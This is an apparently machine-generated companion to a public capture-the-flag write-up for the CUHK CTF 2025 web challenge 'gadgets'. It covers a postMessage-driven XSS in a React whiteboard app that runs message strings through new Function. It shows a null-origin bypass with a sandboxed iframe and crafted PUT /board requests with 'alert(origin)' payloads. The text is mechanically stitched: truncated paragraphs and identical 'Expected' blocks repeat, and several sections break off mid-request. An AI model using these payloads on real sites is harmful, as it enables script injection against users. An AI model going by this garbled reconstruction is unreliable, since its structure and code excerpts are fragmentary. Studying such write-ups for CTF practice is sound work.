# gadgets

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-2BB2AB34C5052D45`
> Repository: siunam321/CTF-Writeups
> Original path: CUHK-CTF-2025/Web-Exploitation/gadgets/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/CUHK-CTF-2025/Web-Exploitation/gadgets/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** CUHK CTF 2025
**Difficulty:** 

## Description

Solved by: @siunam 6 solves / 499 points Overall difficulty for me (From 1-10 stars): ★★★★★★☆☆☆☆

## Concept

Solved by: @siunam 6 solves / 499 points Overall difficulty for me (From 1-10 stars): ★★★★★★☆☆☆☆

## Objective

Reproduce the documented solution for gadgets and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Source Code Review
- Hunting For Client-Side Vulnerabilities!
- Hunting For Client-Side Vulnerabilities! (command 2)
- Hunting For Client-Side Vulnerabilities! (command 3)

## Tools

burpsuite, python, file

## Phases

### exploitation: Source Code Review

In this challenge, we can download a file: In this web application, it has 3 services: Service gadgets-frontend: Written in JavaScript with React.js library Service gadgets-backend: Written in JavaScript with Express.js web application framework Service gadgets-db: Latest version of PostgreSQL First off, where's the flag? What's our objective in this challenge? In backend/.env, we can see that the flag is in the environment variable FLAG: This environment variable is then used in function visit

```bash
FLAG="<REDACTED_FLAG>"
```

**Expected:** ┌[siunam@~/ctf/CUHK-CTF-2025/Web-Exploitation/gadgets]-[2025/10/03|21:44:45(HKT)]
└> file 53_gadgets_f011e1e9f85f3cfb704072bc58cb1119.zip 
53_gadgets_f011e1e9f85f3cfb704072bc58cb1119.zip: Zip archive data, at least v1.0 to extract, compression method=store
┌[siunam@~/ctf/CUHK-CTF-2025/Web-Exploitation/gadgets]-[2025/10/03|21:44:47(HKT)]
└> unzip 53_gadgets_f011e1e9f85f3cfb704072bc58cb1119.zip 
Archive:  53_gadgets_f011e1e9f85f3cfb704072bc58cb1119.zip
   creating: public/
   creating: public/frontend/
  inflating: public/frontend/.prettierrc  
[...]
 extracting: public/backend/.gitignore  
 extracting: public/backend/entrypoint.sh  
  inflating: public/backend/.env
...
const { Builder, Browser, By } = require("selenium-webdriver");
const { Options } = require("selenium-webdriver/chrome");

exports.visit = async (req, res) => {
  [...]
  let options = new Options();
  options.addArguments([
    "--headless=new",
    "--no-sandbox",
    "--disable-dev-shm-usage",
  ]);
  let driver = await new Builder()
    .forBrowser(Browser.CHROME)
    .setChromeOptions(options)
    .build();
  [...]
};
...
exports.visit = async (req, res) => {
  [...]
  await driver.get(process.env.FLAG_DOMAIN);

### analysis: Hunting For Client-Side Vulnerabilities!

In service gadgets-frontend, frontend/app/whiteboard/Whiteboard.tsx, it has the following useEffect hook. If event.data.executeFunction is not falsy, it'll create a new function object using new Function: Hmm... If we can control event.data.functionString, we can execute arbitrary JavaScript code! For example: To do this dynamic function creation, we can dive deeper into function handleMessages from frontend/app/utils.ts: In this function, it'll register a new event listener for event message, a

```javascript
export default function Whiteboard() {
  [...]
  useEffect(() => {
    utils.functions.handleMessages((event) => {
      if (event.origin !== window.origin) return;
      const { data } = event;
      [...]
      if (data.executeFunction) {
        try {
          new Function(data.functionString)(...data.arguments);
        } catch (error) {
          console.error(error);
        }
      }
    });
    [...]
  }, []);
  [...]
}
```

### analysis: Hunting For Client-Side Vulnerabilities! (command 2)

In service gadgets-frontend, frontend/app/whiteboard/Whiteboard.tsx, it has the following useEffect hook. If event.data.executeFunction is not falsy, it'll create a new function object using new Function: Hmm... If we can control event.data.functionString, we can execute arbitrary JavaScript code! For example: To do this dynamic function creation, we can dive deeper into function handleMessages from frontend/app/utils.ts: In this function, it'll register a new event listener for event message, a

```javascript
new Function('console.log(origin)')('');
```

### analysis: Hunting For Client-Side Vulnerabilities! (command 3)

In service gadgets-frontend, frontend/app/whiteboard/Whiteboard.tsx, it has the following useEffect hook. If event.data.executeFunction is not falsy, it'll create a new function object using new Function: Hmm... If we can control event.data.functionString, we can execute arbitrary JavaScript code! For example: To do this dynamic function creation, we can dive deeper into function handleMessages from frontend/app/utils.ts: In this function, it'll register a new event listener for event message, a

```javascript
function handleMessages(
  handler: Parameters>[1],
) {
  window.addEventListener("message", handler);
}
```

### analysis: `postMessage` 101

In modern days, if the application wants to send cross-site requests, the receiver is required to have CORS (Cross-Origin Resource Sharing) configured. For example, if site http://example.com wants to send a cross-site request to site http://foo.com and read its' response, site http://foo.com must have response header Access-Control-Allow-Origin with the value of http://example.com. Otherwise, site http://example.com can't read site http://foo.com's response. How about in JavaScript? Is cross-si

```javascript
const script = document.createElement('script');
script.src = siteExampleSource;
document.body.append(script);
```

### analysis: `postMessage` 101 (command 2)

In modern days, if the application wants to send cross-site requests, the receiver is required to have CORS (Cross-Origin Resource Sharing) configured. For example, if site http://example.com wants to send a cross-site request to site http://foo.com and read its' response, site http://foo.com must have response header Access-Control-Allow-Origin with the value of http://example.com. Otherwise, site http://example.com can't read site http://foo.com's response. How about in JavaScript? Is cross-si

```javascript
window.addEventListener('message', (event) => {
    const script = document.createElement('script');
    script.src = event.data.siteExampleSource;
    document.body.append(script);
});
```

### analysis: `postMessage` 101 (command 3)

In modern days, if the application wants to send cross-site requests, the receiver is required to have CORS (Cross-Origin Resource Sharing) configured. For example, if site http://example.com wants to send a cross-site request to site http://foo.com and read its' response, site http://foo.com must have response header Access-Control-Allow-Origin with the value of http://example.com. Otherwise, site http://example.com can't read site http://foo.com's response. How about in JavaScript? Is cross-si

```javascript
const siteFooWindow = window.open('http://foo.com');
```

### exploitation: `postMessage` Exploitation: Opaque Origin

In the application, the message event handler will verify the sender's origin: In here, the sender's origin must be the current window's origin. Luckily, this can be bypassed via an opaque origin (null origin): https://book.jorianwoltjer.com/web/client-side/cross-site-scripting-xss/postmessage-exploitation#bypassing-window.origin-using-null-origin. If an element has attribute sandbox, and the value doesn't have allow-same-origin, the 's origin will be null. (https://html.spec.whatwg.org/multipag

```javascript
export default function Whiteboard() {
  [...]
  useEffect(() => {
    utils.functions.handleMessages((event) => {
      if (event.origin !== window.origin) return;
      [...]
    });
    [...]
  }, []);
  [...]
}
```

**Expected:** Access to script at 'http://localhost:25053/assets/Whiteboard-CrPhtv-N.js' from origin 'null' has been blocked by CORS policy: No 'Access-Control-Allow-Origin' header is present on the requested resource.
...
;
import * as route0 from "/assets/root-CFGmKD6S.js";
import * as route1 from "/assets/Whiteboard-CrPhtv-N.js";
  window.__reactRouterManifest = {
  [...]
  "routes": {
    [...]
    "whiteboard/Whiteboard": {
      [...]
      "module": "/assets/Whiteboard-CrPhtv-N.js",
      "imports": [
        "/assets/chunk-UH6JLGW7-BuU8Z2XH.js",
        "/assets/utils-BBUCqLXQ.js"
      ],
      [...]
    },
    [...]
  },
  [...]
};

### exploitation: `postMessage` Exploitation: Opaque Origin (command 2)

In the application, the message event handler will verify the sender's origin: In here, the sender's origin must be the current window's origin. Luckily, this can be bypassed via an opaque origin (null origin): https://book.jorianwoltjer.com/web/client-side/cross-site-scripting-xss/postmessage-exploitation#bypassing-window.origin-using-null-origin. If an element has attribute sandbox, and the value doesn't have allow-same-origin, the 's origin will be null. (https://html.spec.whatwg.org/multipag

```javascript
const frame = document.createElement('iframe');
frame.sandbox = 'allow-scripts allow-popups allow-modals allow-top-navigation';

frame.srcdoc = `

const w = window.open('http://foo.com');

setTimeout(() => {
  w.postMessage({ 'siteExampleSource': 'http://example.com/main.js' }, '*');
}, 1000);

`;
document.body.appendChild(frame);
```

**Expected:** Access to script at 'http://localhost:25053/assets/Whiteboard-CrPhtv-N.js' from origin 'null' has been blocked by CORS policy: No 'Access-Control-Allow-Origin' header is present on the requested resource.
...
;
import * as route0 from "/assets/root-CFGmKD6S.js";
import * as route1 from "/assets/Whiteboard-CrPhtv-N.js";
  window.__reactRouterManifest = {
  [...]
  "routes": {
    [...]
    "whiteboard/Whiteboard": {
      [...]
      "module": "/assets/Whiteboard-CrPhtv-N.js",
      "imports": [
        "/assets/chunk-UH6JLGW7-BuU8Z2XH.js",
        "/assets/utils-BBUCqLXQ.js"
      ],
      [...]
    },
    [...]
  },
  [...]
};

### exploitation: `postMessage` Exploitation: `postMessage` Gadget

Another way to exploit it is to find a function that will call postMessage method, and is able to control the message. Luckily, the application has such function in frontend/app/utils.ts: This sendToParent will send messages to the parent window if the current window is NOT the top window. This function is used in frontend/app/whiteboard/Whiteboard.tsx twice: Sadly, we can't control the message when the DOM is loaded. At the very beginning when we're poking around at the application, we can see

```javascript
function sendToParent(payload: any) {
  if (window.top === window) return;
  window.parent.postMessage(payload);
}
```

**Expected:** import * as utils from "~/utils";
[...]
function constructGadget(typeString: GadgetType, data: any): Gadget {
  let gadgetClass: any = utils;
  for (let str of typeString.split(".")) gadgetClass = gadgetClass[str];
  return new gadgetClass(data);
}
...
PUT /board/3d75f548-b331-46ea-8687-e1a36b846d40 HTTP/1.1
Host: localhost:25054
Content-Type: application/json
Content-Length: 131

{"content":{"anything":{"type":"functions.sendToParent","executeFunction":true,"functionString":"alert(origin)","arguments":[""]}}}
...
function sendToParent(payload: any) {
  if (window.top === window) return;
  [...]
}
...
import {
  BoardGadget,
  ButtonGadget,
  ImageGadget,
  InputGadget,
  TextGadget,
} from "./classes/Gadgets";
[...]
export const gadget = {
  paragraph: TextGadget,
  text_input: InputGadget,
  button: ButtonGadget,
  image: ImageGadget,
  board: BoardGadget,
};
...
PUT /board/dce78f03-820c-418f-891f-a49da7e3efe6 HTTP/1.1
Host: localhost:25054
Content-Type: application/json
Content-Length: 131

{"content":{"anything":{"type":"functions.sendToParent","executeFunction":true,"functionString":"alert(origin)","arguments":[""]}}}
...
PUT /board/0aba5d06-4e98-496c-8ca6-0d6b06240961 HTTP/1.

### exploitation: `postMessage` Exploitation: `postMessage` Gadget (command 2)

Another way to exploit it is to find a function that will call postMessage method, and is able to control the message. Luckily, the application has such function in frontend/app/utils.ts: This sendToParent will send messages to the parent window if the current window is NOT the top window. This function is used in frontend/app/whiteboard/Whiteboard.tsx twice: Sadly, we can't control the message when the DOM is loaded. At the very beginning when we're poking around at the application, we can see

```javascript
export default function Whiteboard() {
  [...]
  useEffect(() => {
    [...]
    if (document.readyState === "complete")
      utils.functions.sendToParent({ pageLoaded: true });
    else
      window.addEventListener("load", () =>
        utils.functions.sendToParent({ pageLoaded: true }),
      );
    [...]
  }, []);
  [...]
}
```

**Expected:** import * as utils from "~/utils";
[...]
function constructGadget(typeString: GadgetType, data: any): Gadget {
  let gadgetClass: any = utils;
  for (let str of typeString.split(".")) gadgetClass = gadgetClass[str];
  return new gadgetClass(data);
}
...
PUT /board/3d75f548-b331-46ea-8687-e1a36b846d40 HTTP/1.1
Host: localhost:25054
Content-Type: application/json
Content-Length: 131

{"content":{"anything":{"type":"functions.sendToParent","executeFunction":true,"functionString":"alert(origin)","arguments":[""]}}}
...
function sendToParent(payload: any) {
  if (window.top === window) return;
  [...]
}
...
import {
  BoardGadget,
  ButtonGadget,
  ImageGadget,
  InputGadget,
  TextGadget,
} from "./classes/Gadgets";
[...]
export const gadget = {
  paragraph: TextGadget,
  text_input: InputGadget,
  button: ButtonGadget,
  image: ImageGadget,
  board: BoardGadget,
};
...
PUT /board/dce78f03-820c-418f-891f-a49da7e3efe6 HTTP/1.1
Host: localhost:25054
Content-Type: application/json
Content-Length: 131

{"content":{"anything":{"type":"functions.sendToParent","executeFunction":true,"functionString":"alert(origin)","arguments":[""]}}}
...
PUT /board/0aba5d06-4e98-496c-8ca6-0d6b06240961 HTTP/1.

### exploitation: `postMessage` Exploitation: `postMessage` Gadget (command 3)

Another way to exploit it is to find a function that will call postMessage method, and is able to control the message. Luckily, the application has such function in frontend/app/utils.ts: This sendToParent will send messages to the parent window if the current window is NOT the top window. This function is used in frontend/app/whiteboard/Whiteboard.tsx twice: Sadly, we can't control the message when the DOM is loaded. At the very beginning when we're poking around at the application, we can see

Documented artifact:
{
    "content": {
        "e7c97b33-114c-4650-bb76-8e43c5db6e3c": {
            "id": "e7c97b33-114c-4650-bb76-8e43c5db6e3c",
            "type": "gadget.paragraph",
            "content": "New Gadget",
            "left": 693,
            "top": 631
        }
    }
}

**Expected:** import * as utils from "~/utils";
[...]
function constructGadget(typeString: GadgetType, data: any): Gadget {
  let gadgetClass: any = utils;
  for (let str of typeString.split(".")) gadgetClass = gadgetClass[str];
  return new gadgetClass(data);
}
...
PUT /board/3d75f548-b331-46ea-8687-e1a36b846d40 HTTP/1.1
Host: localhost:25054
Content-Type: application/json
Content-Length: 131

{"content":{"anything":{"type":"functions.sendToParent","executeFunction":true,"functionString":"alert(origin)","arguments":[""]}}}
...
function sendToParent(payload: any) {
  if (window.top === window) return;
  [...]
}
...
import {
  BoardGadget,
  ButtonGadget,
  ImageGadget,
  InputGadget,
  TextGadget,
} from "./classes/Gadgets";
[...]
export const gadget = {
  paragraph: TextGadget,
  text_input: InputGadget,
  button: ButtonGadget,
  image: ImageGadget,
  board: BoardGadget,
};
...
PUT /board/dce78f03-820c-418f-891f-a49da7e3efe6 HTTP/1.1
Host: localhost:25054
Content-Type: application/json
Content-Length: 131

{"content":{"anything":{"type":"functions.sendToParent","executeFunction":true,"functionString":"alert(origin)","arguments":[""]}}}
...
PUT /board/0aba5d06-4e98-496c-8ca6-0d6b06240961 HTTP/1.

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `CUHK-CTF-2025/Web-Exploitation/gadgets/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/CUHK-CTF-2025/Web-Exploitation/gadgets/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
